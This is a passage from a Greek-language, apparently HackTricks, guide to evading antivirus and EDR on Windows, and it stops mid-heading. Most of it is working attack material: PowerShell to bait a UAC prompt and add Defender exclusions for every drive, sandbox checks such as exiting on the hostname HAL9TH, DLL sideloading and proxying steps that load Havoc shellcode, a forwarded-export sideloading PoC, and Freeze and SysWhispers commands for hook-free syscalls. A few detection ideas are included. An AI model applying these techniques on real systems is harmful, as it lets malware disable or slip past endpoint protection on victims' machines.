# <span class="translation-source-anchor" id="antivirus-av-bypass"></span>Παράκαμψη antivirus (AV)

{{#include ../banners/hacktricks-training.md}}

**Αυτή η σελίδα γράφτηκε αρχικά από τον/την** [**@m2rc_p**](https://twitter.com/m2rc_p)!

## <span class="translation-source-anchor" id="stop-defender"></span>Διακοπή του Defender

- [defendnot](https://github.com/es3n1n/defendnot): Ένα εργαλείο για να σταματήσει τη λειτουργία του Windows Defender.
- [no-defender](https://github.com/es3n1n/no-defender): Ένα εργαλείο για να σταματήσει τη λειτουργία του Windows Defender, προσποιούμενο ότι υπάρχει άλλο antivirus.
- [Απενεργοποίηση του Defender αν είστε διαχειριστής](basic-powershell-for-pentesters/README.md)

### <span class="translation-source-anchor" id="installer-style-uac-bait-before-tampering-with-defender"></span>Δόλωμα UAC τύπου προγράμματος εγκατάστασης πριν από την παραποίηση του Defender

Οι δημόσια διαθέσιμοι φορτωτές που μεταμφιέζονται συχνά σε cheat παιχνιδιών διανέμονται ως μη υπογεγραμμένα προγράμματα εγκατάστασης Node.js/Nexe, τα οποία πρώτα **ζητούν από τον χρήστη αυξημένα δικαιώματα** και μόνο μετά εξουδετερώνουν το Defender. Η διαδικασία είναι απλή:

1. Ελέγχουν αν υπάρχει περιβάλλον διαχειριστή με την εντολή `net session`. Η εντολή πετυχαίνει μόνο όταν ο καλών έχει δικαιώματα διαχειριστή, επομένως μια αποτυχία σημαίνει ότι ο φορτωτής εκτελείται ως απλός χρήστης.
2. Επανεκκινούν αμέσως τον εαυτό τους με τη ρήτρα `RunAs` για να εμφανιστεί η αναμενόμενη προτροπή συναίνεσης UAC, διατηρώντας παράλληλα την αρχική γραμμή εντολών.

```powershell
if (-not (net session 2>$null)) {
    powershell -WindowStyle Hidden -Command "Start-Process cmd.exe -Verb RunAs -WindowStyle Hidden -ArgumentList '/c ""`<path_to_loader`>""'"
    exit
}
```

Τα θύματα πιστεύουν ήδη ότι εγκαθιστούν «σπασμένο» λογισμικό, οπότε συνήθως αποδέχονται την προτροπή, δίνοντας στο κακόβουλο λογισμικό τα δικαιώματα που χρειάζεται για να αλλάξει την πολιτική του Defender.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="blanket-mppreference-exclusions-for-every-drive-letter"></span>Καθολικές εξαιρέσεις `MpPreference` για κάθε γράμμα μονάδας δίσκου

Μόλις αποκτήσουν αυξημένα δικαιώματα, οι αλυσίδες τύπου GachiLoader μεγιστοποιούν τα τυφλά σημεία του Defender αντί να διακόπτουν εντελώς την υπηρεσία. Ο φορτωτής πρώτα τερματίζει την εφαρμογή επιτήρησης του γραφικού περιβάλλοντος (`taskkill /F /IM SecHealthUI.exe`) και στη συνέχεια προσθέτει **εξαιρετικά ευρείες εξαιρέσεις** , ώστε να μην είναι δυνατή η σάρωση κάθε προφίλ χρήστη, καταλόγου συστήματος και αφαιρούμενου δίσκου:

```powershell
$targets = @('C:\Users\', 'C:\ProgramData\', 'C:\Windows\')
Get-PSDrive -PSProvider FileSystem | ForEach-Object { $targets += $_.Root }
$targets | Sort-Object -Unique | ForEach-Object { Add-MpPreference -ExclusionPath $_ }
Add-MpPreference -ExclusionExtension '.sys'
```

Βασικές παρατηρήσεις:

- Ο βρόχος περνά από κάθε προσαρτημένο σύστημα αρχείων (D:\, E:\, USB sticks κ.λπ.), ώστε **να αγνοείται κάθε μελλοντικό φορτίο που αποθηκεύεται οπουδήποτε στον δίσκο**.
- Η εξαίρεση της επέκτασης `.sys` είναι προληπτική — οι εισβολείς διατηρούν τη δυνατότητα να φορτώσουν αργότερα μη υπογεγραμμένα προγράμματα οδήγησης χωρίς να χρειαστεί να ξαναπειράξουν το Defender.
- Όλες οι αλλαγές καταχωρίζονται στο `HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions`, επιτρέποντας στα επόμενα στάδια να επιβεβαιώσουν ότι οι εξαιρέσεις παραμένουν ή να τις επεκτείνουν χωρίς να ενεργοποιήσουν ξανά το UAC.

Επειδή δεν διακόπτεται καμία υπηρεσία του Defender, οι απλοϊκοί έλεγχοι κατάστασης εξακολουθούν να αναφέρουν «το antivirus είναι ενεργό», παρόλο που η προστασία σε πραγματικό χρόνο δεν ελέγχει ποτέ αυτές τις διαδρομές.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="av-evasion-methodology"></span>**Μεθοδολογία αποφυγής antivirus**

Επί του παρόντος, τα antivirus χρησιμοποιούν διαφορετικές μεθόδους για να ελέγξουν αν ένα αρχείο είναι κακόβουλο: στατική ανίχνευση, δυναμική ανάλυση και, για τα πιο προηγμένα EDR, συμπεριφορική ανάλυση.

### <span class="translation-source-anchor" id="static-detection"></span>**Στατική ανίχνευση**

Η στατική ανίχνευση επιτυγχάνεται με τον εντοπισμό γνωστών κακόβουλων συμβολοσειρών ή ακολουθιών byte σε ένα δυαδικό αρχείο ή σενάριο, καθώς και με την εξαγωγή πληροφοριών από το ίδιο το αρχείο (π.χ. περιγραφή αρχείου, όνομα εταιρείας, ψηφιακές υπογραφές, εικονίδιο, άθροισμα ελέγχου κ.λπ.). Αυτό σημαίνει ότι η χρήση γνωστών δημόσιων εργαλείων μπορεί να σας κάνει ευκολότερα στόχο εντοπισμού, καθώς πιθανότατα έχουν ήδη αναλυθεί και χαρακτηριστεί κακόβουλα. Υπάρχουν μερικοί τρόποι για να παρακαμφθεί αυτό το είδος ανίχνευσης:

- **Κρυπτογράφηση**

Αν κρυπτογραφήσετε το δυαδικό αρχείο, το AV δεν θα μπορεί να εντοπίσει το πρόγραμμά σας, αλλά θα χρειαστείτε κάποιο είδος φορτωτή για να το αποκρυπτογραφήσει και να το εκτελέσει στη μνήμη.

- **Συσκότιση**

Μερικές φορές αρκεί να αλλάξετε ορισμένες συμβολοσειρές στο δυαδικό αρχείο ή στο σκριπτ σας για να ξεγελάσετε το AV, αλλά αυτό μπορεί να είναι χρονοβόρο, ανάλογα με το τι προσπαθείτε να συσκοτίσετε.

- **Προσαρμοσμένα εργαλεία**

Αν αναπτύξετε τα δικά σας εργαλεία, δεν θα υπάρχουν γνωστές κακόβουλες υπογραφές, αλλά αυτό απαιτεί πολύ χρόνο και προσπάθεια.

> [!TIP]
> Ένας καλός τρόπος για να ελέγξετε τον στατικό εντοπισμό από το Windows Defender είναι το [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck). Ουσιαστικά, χωρίζει το αρχείο σε πολλαπλά τμήματα και ζητά από το Defender να σαρώσει το καθένα ξεχωριστά· έτσι, μπορεί να σας δείξει ακριβώς ποιες συμβολοσειρές ή ποια byte στο δυαδικό αρχείο σας επισημαίνονται.

Συνιστώ ανεπιφύλακτα να δείτε αυτήν τη [λίστα αναπαραγωγής στο YouTube](https://www.youtube.com/playlist?list=PLj05gPj8rk_pkb12mDe4PgYZ5qPxhGKGf) σχετικά με πρακτικές τεχνικές αποφυγής του AV.

### <span class="translation-source-anchor" id="offline-pe-feature-tests-for-static-classifiers"></span>Δοκιμές χαρακτηριστικών PE εκτός σύνδεσης για στατικούς ταξινομητές

Τα byte των συμπιεσμένων ή κρυπτογραφημένων payload είναι μόνο μία από τις εισόδους ενός στατικού ταξινομητή. Το EMBER2024 εξάγει χαρακτηριστικά PE, όπως εισαγωγές, εξαγωγές, ενότητες, κεφαλίδες και δεδομένα Authenticode.<sup>[[48]](#references)</sup> Σε ένα πείραμα με φορτωτή, η προσθήκη 141 εισαγωγών που έμοιαζαν ακίνδυνες μείωσε τη βαθμολογία κακόβουλης δραστηριότητας του EMBER2024 κατά 93%, ενώ οι εισαγωγές που σχετίζονται με κακόβουλο λογισμικό την αύξησαν. Αυτό είναι αποτέλεσμα για το συγκεκριμένο μοντέλο και τα συγκεκριμένα δείγματα, όχι αξιόπιστος τρόπος παράκαμψης ενός συγκεκριμένου προϊόντος AV/EDR.<sup>[[50]](#references)</sup>

Για μια εξουσιοδοτημένη δοκιμή φορτωτή, διατηρήστε σταθερά το payload και τη διαδρομή εκτέλεσης, αλλάξτε μία προβλεπόμενη μεταβλητή κατασκευής ανά παραλλαγή και συγκρίνετε τις βαθμολογίες εκτός σύνδεσης. Εξετάστε τα χαρακτηριστικά PE που προκύπτουν, καθώς μια αλλαγή κατασκευής μπορεί να επηρεάσει περισσότερες από μία ομάδες χαρακτηριστικών.<sup>[[49]](#references)[[50]](#references)</sup> Για να διατηρήσετε τις προβλεπόμενες εισαγωγές στον IAT, καλέστε τα επιλεγμένα Win32 API από κώδικα που μπορεί να εκτελεστεί. Μεταβάλλετε την επιλογή και κατανείμετε τα σημεία κλήσης σε διαφορετικές κατασκευές, αντί να δημιουργήσετε μια σταθερή συνάρτηση παραλλαγής που θα μπορούσε να γίνει υπογραφή. Το πείραμα ανέφερε επίσης χαμηλότερες βαθμολογίες με έγκυρη υπογραφή κώδικα, καταχωρίσεις εξαγωγής και περισσότερες συναρτήσεις που αυξάνουν το μέγεθος του `.pdata`· η μη έγκυρη υπογραφή είχε μικρή επίδραση, ενώ η επίδραση του `.pdata` ήταν μικρή.<sup>[[50]](#references)</sup>

Το πακέτο `thrember` παρέχει εξαγωγή χαρακτηριστικών και μοντέλα συγκριτικής αξιολόγησης. Αφού το εγκαταστήσετε, χρησιμοποιήστε το `thrember.download_models("models")` με έναν υπάρχοντα κατάλογο `models` και, στη συνέχεια, εκτελέστε τον βαθμολογητή από τον γονικό κατάλογό του: η βοηθητική συνάρτηση λήψης αλλάζει τον τρέχοντα κατάλογο εργασίας. Ο ταξινομητής PE μπορεί να βαθμολογήσει έναν κατάλογο με εκδόσεις κατασκευής χωρίς να τις υποβάλει σε υπηρεσία σάρωσης:<sup>[[48]](#references)</sup>

```python
from pathlib import Path
import lightgbm as lgb
import thrember

model = lgb.Booster(model_file="models/EMBER2024_PE.model")
for sample in sorted(Path("builds").glob("*.exe")):
    print(sample, thrember.predict_sample(model, sample.read_bytes()))
```

Διατηρήστε σταθερές τις εκδόσεις του μοντέλου και του εξαγωγέα χαρακτηριστικών κατά τη σύγκριση. Μια χαμηλότερη βαθμολογία εκτός σύνδεσης δείχνει μόνο πώς αντιδρά αυτός ο ταξινομητής στο τροποποιημένο δυαδικό αρχείο· δεν αποδεικνύει αποφυγή της συμπεριφορικής ανάλυσης, της εξομοίωσης, ή διαφορετικού μοντέλου κάποιου προμηθευτή.<sup>[[49]](#references)[[50]](#references)</sup> Για [πολυμορφισμό ανά κατασκευή και παραλλαγή του εξωτερικού δυαδικού αρχείου σε εικονικοποιημένα payload](virtualized-payload-execution.md#camouflaging-the-outer-go-executable), ανατρέξτε στο ξεχωριστό μοντέλο εκτέλεσης.

### <span class="translation-source-anchor" id="dynamic-analysis"></span>**Δυναμική ανάλυση**

Δυναμική ανάλυση είναι όταν το AV εκτελεί το δυαδικό αρχείο σας σε ένα sandbox και παρακολουθεί για κακόβουλη δραστηριότητα (π.χ. προσπάθεια αποκρυπτογράφησης και ανάγνωσης των κωδικών πρόσβασης του προγράμματος περιήγησής σας, δημιουργία minidump του LSASS κ.λπ.). Αυτό το μέρος μπορεί να είναι λίγο πιο δύσκολο, αλλά ακολουθούν μερικά πράγματα που μπορείτε να κάνετε για να αποφύγετε τα sandbox.

- **Αναμονή πριν από την εκτέλεση** Ανάλογα με τον τρόπο υλοποίησης, μπορεί να είναι ένας εξαιρετικός τρόπος παράκαμψης της δυναμικής ανάλυσης του AV. Τα AV έχουν πολύ λίγο χρόνο για να σαρώσουν αρχεία, ώστε να μην παρεμποδίζεται η ροή εργασιών του χρήστη. Επομένως, οι μεγάλες περίοδοι αναμονής μπορούν να διαταράξουν την ανάλυση των δυαδικών αρχείων. Το πρόβλημα είναι ότι πολλά sandbox των AV μπορούν απλώς να παρακάμψουν την αναμονή, ανάλογα με τον τρόπο υλοποίησής της.
- **Έλεγχος πόρων του μηχανήματος** Συνήθως τα sandbox διαθέτουν ελάχιστους πόρους (π.χ. < 2 GB RAM), διαφορετικά θα μπορούσαν να επιβραδύνουν τον υπολογιστή του χρήστη. Μπορείτε επίσης να γίνετε πολύ δημιουργικοί εδώ, για παράδειγμα ελέγχοντας τη θερμοκρασία της CPU ή ακόμη και τις στροφές των ανεμιστήρων· δεν θα είναι όλα υλοποιημένα στο sandbox.
- **Έλεγχοι ειδικοί για το μηχάνημα** Αν θέλετε να στοχεύσετε έναν χρήστη του οποίου ο σταθμός εργασίας είναι συνδεδεμένος στον τομέα «contoso.local», μπορείτε να ελέγξετε τον τομέα του υπολογιστή για να δείτε αν αντιστοιχεί σε αυτόν που έχετε ορίσει. Αν δεν αντιστοιχεί, μπορείτε να τερματίσετε το πρόγραμμά σας.

Αποδεικνύεται ότι το όνομα υπολογιστή του sandbox του Microsoft Defender είναι HAL9TH, οπότε μπορείτε να ελέγξετε το όνομα του υπολογιστή στο κακόβουλο λογισμικό σας πριν από την ενεργοποίησή του. Αν το όνομα είναι HAL9TH, σημαίνει ότι βρίσκεστε μέσα στο sandbox του Defender, επομένως μπορείτε να τερματίσετε το πρόγραμμά σας.

<figure><img src="../images/image (209).png" alt=""><figcaption><p>πηγή: <a href="https://youtu.be/StSLxFbVz0M?t=1439">https://youtu.be/StSLxFbVz0M?t=1439</a></p></figcaption></figure>

Μερικές ακόμη πολύ καλές συμβουλές από τον/την [@mgeeky](https://twitter.com/mariuszbit) για την αντιμετώπιση των sandbox

<figure><img src="../images/image (248).png" alt=""><figcaption><p><a href="https://discord.com/servers/red-team-vx-community-1012733841229746240">Discord του Red Team VX</a> κανάλι #malware-dev</p></figcaption></figure>

Όπως αναφέραμε νωρίτερα σε αυτήν την ανάρτηση, τα **δημόσια εργαλεία** τελικά **εντοπίζονται**, επομένως θα πρέπει να αναρωτηθείτε το εξής:

Για παράδειγμα, αν θέλετε να κάνετε dump του LSASS, **χρειάζεται πραγματικά να χρησιμοποιήσετε το mimikatz**; Ή θα μπορούσατε να χρησιμοποιήσετε ένα διαφορετικό, λιγότερο γνωστό έργο που κάνει επίσης dump του LSASS.

Η σωστή απάντηση είναι πιθανότατα το δεύτερο. Για παράδειγμα, το mimikatz είναι μάλλον ένα από τα πιο γνωστά — αν όχι το πιο γνωστό — κακόβουλα προγράμματα για τα AV και τα EDR. Παρότι το ίδιο το έργο είναι εξαιρετικό, είναι επίσης εφιάλτης να το χρησιμοποιήσει κανείς για να παρακάμψει τα AV, οπότε απλώς αναζητήστε εναλλακτικές λύσεις για αυτό που προσπαθείτε να πετύχετε.

> [!TIP]
> Όταν τροποποιείτε τα payload σας για να αποφύγετε τον εντοπισμό, φροντίστε να **απενεργοποιήσετε την αυτόματη υποβολή δειγμάτων** στο Defender και, σας παρακαλώ, σοβαρά, **ΜΗΝ ΑΝΕΒΑΣΕΤΕ ΣΤΟ VIRUSTOTAL** αν στόχος σας είναι να αποφύγετε τον εντοπισμό μακροπρόθεσμα. Αν θέλετε να ελέγξετε αν το payload σας εντοπίζεται από κάποιο συγκεκριμένο AV, εγκαταστήστε το σε μια εικονική μηχανή, προσπαθήστε να απενεργοποιήσετε την αυτόματη υποβολή δειγμάτων και δοκιμάστε το εκεί μέχρι να μείνετε ικανοποιημένοι με το αποτέλεσμα.

## <span class="translation-source-anchor" id="exes-vs-dlls"></span>EXE έναντι DLL

Όποτε είναι δυνατόν, να **προτιμάτε πάντα τη χρήση DLL για αποφυγή εντοπισμού**. Από την εμπειρία μου, τα αρχεία DLL συνήθως **εντοπίζονται πολύ λιγότερο** και αναλύονται λιγότερο, επομένως είναι ένα πολύ απλό τέχνασμα για την αποφυγή εντοπισμού σε ορισμένες περιπτώσεις (αν, φυσικά, το payload σας μπορεί να εκτελεστεί ως DLL).

Όπως βλέπουμε σε αυτήν την εικόνα, ένα payload DLL από το Havoc έχει ποσοστό εντοπισμού 4/26 στο antiscan.me, ενώ το payload EXE έχει ποσοστό εντοπισμού 7/26.

<figure><img src="../images/image (1130).png" alt=""><figcaption><p>σύγκριση στο antiscan.me ενός κανονικού payload EXE του Havoc με ένα κανονικό payload DLL του Havoc</p></figcaption></figure>

Τώρα θα παρουσιάσουμε μερικά κόλπα που μπορείτε να χρησιμοποιήσετε με αρχεία DLL για να γίνετε πολύ πιο δυσδιάκριτοι.

## <span class="translation-source-anchor" id="dll-sideloading--proxying"></span>DLL sideloading και proxying

Το **DLL sideloading** εκμεταλλεύεται τη σειρά αναζήτησης DLL που χρησιμοποιεί ο loader, τοποθετώντας την εφαρμογή-θύμα και τα κακόβουλα payload δίπλα-δίπλα.

Μπορείτε να εντοπίσετε προγράμματα ευάλωτα σε DLL sideloading χρησιμοποιώντας το [Siofra](https://github.com/Cybereason/siofra) και το ακόλουθο σενάριο PowerShell:

```bash
Get-ChildItem -Path "C:\Program Files\" -Filter *.exe -Recurse -File -Name| ForEach-Object {
    $binarytoCheck = "C:\Program Files\" + $_
    C:\Users\user\Desktop\Siofra64.exe --mode file-scan --enum-dependency --dll-hijack -f $binarytoCheck
}
```

Αυτή η εντολή θα εμφανίσει τη λίστα των προγραμμάτων μέσα στο "C:\Program Files\\" που είναι ευάλωτα σε DLL hijacking, καθώς και τα αρχεία DLL που επιχειρούν να φορτώσουν.

Συνιστώ ανεπιφύλακτα να **εξερευνήσετε μόνοι σας τα προγράμματα που είναι ευάλωτα σε DLL hijacking/sideloading**· αυτή η τεχνική είναι αρκετά διακριτική όταν εφαρμόζεται σωστά, αλλά αν χρησιμοποιήσετε προγράμματα DLL sideloading που είναι ευρέως γνωστά, μπορεί να εντοπιστείτε εύκολα.

Απλώς τοποθετώντας ένα κακόβουλο DLL με το όνομα που αναμένει να φορτώσει ένα πρόγραμμα, δεν θα φορτωθεί το payload σας, καθώς το πρόγραμμα αναμένει να υπάρχουν συγκεκριμένες συναρτήσεις μέσα σε αυτό το DLL. Για να διορθώσουμε αυτό το πρόβλημα, θα χρησιμοποιήσουμε μια άλλη τεχνική που ονομάζεται **DLL Proxying/Forwarding**.

Το **DLL Proxying** προωθεί τις κλήσεις που πραγματοποιεί ένα πρόγραμμα από το proxy DLL (το οποίο είναι και κακόβουλο) στο αρχικό DLL, διατηρώντας έτσι τη λειτουργικότητα του προγράμματος και επιτρέποντάς σας να ελέγξετε την εκτέλεση του payload σας.

Θα χρησιμοποιήσω το έργο [SharpDLLProxy](https://github.com/Flangvik/SharpDllProxy) του [@flangvik](https://twitter.com/Flangvik/)

Αυτά είναι τα βήματα που ακολούθησα:

```
1. Find an application vulnerable to DLL Sideloading (siofra or using Process Hacker)
2. Generate some shellcode (I used Havoc C2)
3. (Optional) Encode your shellcode using Shikata Ga Nai (https://github.com/EgeBalci/sgn)
4. Use SharpDLLProxy to create the proxy dll (.\SharpDllProxy.exe --dll .\mimeTools.dll --payload .\demon.bin)
```

Η τελευταία εντολή θα μας δώσει 2 αρχεία: ένα πρότυπο πηγαίου κώδικα DLL και το αρχικό DLL μετονομασμένο.

<figure><img src="../images/sharpdllproxy.gif" alt=""><figcaption></figcaption></figure>

```
5. Create a new visual studio project (C++ DLL), paste the code generated by SharpDLLProxy (Under output_dllname/dllname_pragma.c) and compile. Now you should have a proxy dll which will load the shellcode you've specified and also forward any calls to the original DLL.
```

Αυτά είναι τα αποτελέσματα:

<figure><img src="../images/dll_sideloading_demo.gif" alt=""><figcaption></figcaption></figure>

Τόσο το shellcode μας (κωδικοποιημένο με [SGN](https://github.com/EgeBalci/sgn)) όσο και το proxy DLL έχουν ποσοστό ανίχνευσης 0/26 στο [antiscan.me](https://antiscan.me)! Θα το θεωρούσα επιτυχία.

<figure><img src="../images/image (193).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Συνιστώ **ανεπιφύλακτα** να παρακολουθήσετε το [VOD του S3cur3Th1sSh1t στο Twitch](https://www.twitch.tv/videos/1644171543) σχετικά με το DLL Sideloading, καθώς και το [βίντεο του ippsec](https://www.youtube.com/watch?v=3eROsG_WNpE), για να μάθετε περισσότερα και σε μεγαλύτερο βάθος για όσα συζητήσαμε.

### <span class="translation-source-anchor" id="abusing-forwarded-exports-forwardsideloading"></span>Κατάχρηση προωθούμενων εξαγωγών (ForwardSideLoading)

Οι μονάδες PE των Windows μπορούν να εξάγουν συναρτήσεις που είναι στην πραγματικότητα «forwarders»: αντί να δείχνει σε κώδικα, η εγγραφή εξαγωγής περιέχει μια συμβολοσειρά ASCII της μορφής `TargetDll.TargetFunc`. Όταν ένας καλών επιλύει την εξαγωγή, ο φορτωτής των Windows:

- Φορτώνει το `TargetDll`, αν δεν έχει ήδη φορτωθεί
- Επιλύει το `TargetFunc` από αυτό

Βασικές συμπεριφορές που πρέπει να κατανοήσετε:
- Αν το `TargetDll` είναι KnownDLL, παρέχεται από τον προστατευμένο χώρο ονομάτων KnownDLLs (π.χ. ntdll, kernelbase, ole32).<sup>[[15]](#references)</sup>
- Αν το `TargetDll` δεν είναι KnownDLL, χρησιμοποιείται η κανονική σειρά αναζήτησης DLL, η οποία περιλαμβάνει τον κατάλογο της μονάδας που εκτελεί την προώθηση.

Αυτό επιτρέπει μια έμμεση τεχνική sideloading: εντοπίστε ένα υπογεγραμμένο DLL που εξάγει μια συνάρτηση προωθημένη σε όνομα μονάδας που δεν είναι KnownDLL και, στη συνέχεια, τοποθετήστε δίπλα του ένα DLL υπό τον έλεγχο του επιτιθέμενου, με όνομα ακριβώς ίδιο με το όνομα της προωθούμενης μονάδας. Όταν καλείται η προωθούμενη εξαγωγή, ο φορτωτής επιλύει την προώθηση και φορτώνει το DLL σας από τον ίδιο κατάλογο, εκτελώντας το DllMain σας.<sup>[[13]](#references)</sup>

Παράδειγμα που παρατηρήθηκε στα Windows 11:

```
keyiso.dll KeyIsoSetAuditingInterface -> NCRYPTPROV.SetAuditingInterface
```

Το `NCRYPTPROV.dll` δεν είναι KnownDLL, επομένως επιλύεται μέσω της κανονικής σειράς αναζήτησης.

PoC (αντιγραφή-επικόλληση):
1) Αντιγράψτε το υπογεγραμμένο DLL συστήματος σε έναν κατάλογο με δυνατότητα εγγραφής
```
copy C:\Windows\System32\keyiso.dll C:\test\
```
2) Τοποθετήστε ένα κακόβουλο `NCRYPTPROV.dll` στον ίδιο κατάλογο. Ένα ελάχιστο DllMain αρκεί για την εκτέλεση κώδικα· δεν χρειάζεται να υλοποιήσετε την προωθούμενη συνάρτηση για να ενεργοποιηθεί το DllMain.
```c
// x64: x86_64-w64-mingw32-gcc -shared -o NCRYPTPROV.dll ncryptprov.c
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved){
    if (reason == DLL_PROCESS_ATTACH){
        HANDLE h = CreateFileA("C\\\\test\\\\DLLMain_64_DLL_PROCESS_ATTACH.txt", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if(h!=INVALID_HANDLE_VALUE){ const char *m = "hello"; DWORD w; WriteFile(h,m,5,&w,NULL); CloseHandle(h);}        
    }
    return TRUE;
}
```
3) Ενεργοποιήστε την προώθηση με ένα υπογεγραμμένο LOLBin:
```
rundll32.exe C:\test\keyiso.dll, KeyIsoSetAuditingInterface
```

Παρατηρούμενη συμπεριφορά:
- Το rundll32 (υπογεγραμμένο) φορτώνει το side-by-side `keyiso.dll` (υπογεγραμμένο)
- Κατά την επίλυση του `KeyIsoSetAuditingInterface`, ο φορτωτής ακολουθεί την προώθηση προς το `NCRYPTPROV.SetAuditingInterface`
- Στη συνέχεια, ο φορτωτής φορτώνει το `NCRYPTPROV.dll` από το `C:\test` και εκτελεί το `DllMain`
- Αν δεν υλοποιείται το `SetAuditingInterface`, θα λάβετε σφάλμα «missing API» μόνο αφού έχει ήδη εκτελεστεί το `DllMain`

Συμβουλές για τον εντοπισμό:
- Εστιάστε σε προωθημένες εξαγωγές όπου η μονάδα-στόχος δεν είναι KnownDLL. Τα KnownDLL παρατίθενται στην ενότητα `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs`.
- Μπορείτε να απαριθμήσετε προωθημένες εξαγωγές με εργαλεία όπως:
```
dumpbin /exports C:\Windows\System32\keyiso.dll
# forwarders appear with a forwarder string e.g., NCRYPTPROV.SetAuditingInterface
```
- Δείτε την απογραφή προωθητών των Windows 11 για να αναζητήσετε υποψήφιες περιπτώσεις: https://hexacorn.com/d/apis_fwd.txt<sup>[[14]](#references)</sup>

Ιδέες για ανίχνευση/άμυνα:
- Παρακολουθήστε τα LOLBins (π.χ. rundll32.exe) που φορτώνουν υπογεγραμμένα DLL από διαδρομές εκτός συστήματος και στη συνέχεια φορτώνουν μη-KnownDLL με το ίδιο βασικό όνομα από τον ίδιο κατάλογο
- Ειδοποιήστε για αλυσίδες διεργασιών/μονάδων όπως: `rundll32.exe` → μη συστημικό `keyiso.dll` → `NCRYPTPROV.dll` σε διαδρομές εγγράψιμες από τον χρήστη
- Εφαρμόστε πολιτικές ακεραιότητας κώδικα (WDAC/AppLocker) και απαγορεύστε την εγγραφή και εκτέλεση στους καταλόγους εφαρμογών

## <span class="translation-source-anchor" id="freeze"></span>[**Πάγωμα**](https://github.com/optiv/Freeze)

`Freeze is a payload toolkit for bypassing EDRs using suspended processes, direct syscalls, and alternative execution methods`

Μπορείτε να χρησιμοποιήσετε το Freeze για να φορτώσετε και να εκτελέσετε τον shellcode σας με μυστικό τρόπο.

```
Git clone the Freeze repo and build it (git clone https://github.com/optiv/Freeze.git && cd Freeze && go build Freeze.go)
1. Generate some shellcode, in this case I used Havoc C2.
2. ./Freeze -I demon.bin -encrypt -O demon.exe
3. Profit, no alerts from defender
```

<figure><img src="../images/freeze_demo_hacktricks.gif" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Η αποφυγή ανίχνευσης είναι απλώς ένα παιχνίδι γάτας και ποντικιού· ό,τι λειτουργεί σήμερα μπορεί να ανιχνευθεί αύριο, γι’ αυτό μην βασίζεστε ποτέ σε ένα μόνο εργαλείο και, αν είναι δυνατόν, δοκιμάστε να συνδυάσετε πολλές τεχνικές αποφυγής.

## <span class="translation-source-anchor" id="directindirect-syscalls--ssn-resolution-syswhispers4"></span>Άμεσες/έμμεσες κλήσεις συστήματος και επίλυση SSN (SysWhispers4)

Τα EDR συχνά τοποθετούν **inline hooks σε λειτουργία χρήστη** στα stubs κλήσεων συστήματος του `ntdll.dll`. Για να παρακάμψετε αυτά τα hooks, μπορείτε να δημιουργήσετε stubs **άμεσων** ή **έμμεσων** κλήσεων συστήματος που φορτώνουν το σωστό **SSN** (Αριθμό Υπηρεσίας Συστήματος) και μεταβαίνουν σε λειτουργία πυρήνα χωρίς να εκτελέσουν το σημείο εισόδου της hooked εξαγωγής.<sup>[[32]](#references)</sup>

**Επιλογές κλήσης:**
- **Άμεση (ενσωματωμένη)**: εκπέμπει μια εντολή `syscall`/`sysenter`/`SVC #0` στο παραγόμενο stub (χωρίς να γίνεται κλήση εξαγωγής του `ntdll`).
- **Έμμεση**: μεταβαίνει σε ένα υπάρχον gadget `syscall` μέσα στο `ntdll`, ώστε η μετάβαση στον πυρήνα να φαίνεται ότι προέρχεται από το `ntdll` (χρήσιμο για αποφυγή ευρετικών ανιχνεύσεων)· η **τυχαιοποιημένη έμμεση** επιλογή διαλέγει ένα gadget από μια δεξαμενή σε κάθε κλήση.
- **Αναζήτηση egg**: αποφύγετε την ενσωμάτωση της στατικής ακολουθίας opcode `0F 05` στον δίσκο· επιλύστε μια ακολουθία κλήσης συστήματος κατά τον χρόνο εκτέλεσης.

**Στρατηγικές επίλυσης SSN ανθεκτικές σε hooks:**
- **FreshyCalls (ταξινόμηση VA)**: συνάγετε τα SSN ταξινομώντας τα stubs των κλήσεων συστήματος κατά εικονική διεύθυνση, αντί να διαβάζετε τα bytes των stubs.
- **SyscallsFromDisk**: αντιστοιχίστε στη μνήμη ένα καθαρό `\KnownDlls\ntdll.dll`, διαβάστε τα SSN από το `.text` του και, στη συνέχεια, καταργήστε την αντιστοίχιση (παρακάμπτει όλα τα hooks στη μνήμη).
- **RecycledGate**: συνδυάζει τη συναγωγή SSN με ταξινόμηση VA και την επικύρωση opcode όταν ένα stub είναι καθαρό· ανιχνεύσει hook, καταφεύγει στη συναγωγή μέσω VA.
- **HW Breakpoint**: ορίστε το DR0 στην εντολή `syscall` και χρησιμοποιήστε ένα VEH για να καταγράψετε το SSN από το `EAX` κατά την εκτέλεση, χωρίς ανάλυση των bytes που έχουν υποστεί hook.

Παράδειγμα χρήσης του SysWhispers4:
```bash
# Indirect syscalls + hook-resistant resolution
python syswhispers.py --preset injection --method indirect --resolve recycled

# Resolve SSNs from a clean on-disk ntdll
python syswhispers.py --preset injection --method indirect --resolve from_disk --unhook-ntdll

# Hardware breakpoint SSN extraction
python syswhispers.py --functions NtAllocateVirtualMemory,NtCreateThreadEx --resolve hw_breakpoint
```

Κατά την ανάλυση καθαρών εξαγωγών κλήσεων συστήματος x64 από το `ntdll` για την εύρεση SSN, επιτρέψτε τόσο το `4C 8B D1 B8` (`mov r10, rcx; mov eax, imm32`) όσο και την ίδια ακολουθία με πρόθεμα το `F3 0F 1E FA` (`endbr64`). Η δεύτερη περίπτωση είναι ένα stub με πρόθεμα CET: ένας αναλυτής που υποθέτει ότι το SSN βρίσκεται πάντα σε μια σταθερή θέση θα το παραβλέψει. Αν αποτύχει η αρχικοποίηση έμμεσων κλήσεων συστήματος και ο φορτωτής επιστρέψει στη χρήση του `GetProcAddress`, οι κλήσεις μέσω αυτών των εξαγωγών ενδέχεται να συναντήσουν ξανά hooks λειτουργίας χρήστη.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="alternate-syscall-exports-in-tprtdlldll"></span>Εναλλακτικές εξαγωγές κλήσεων συστήματος στο `tprtdll.dll`

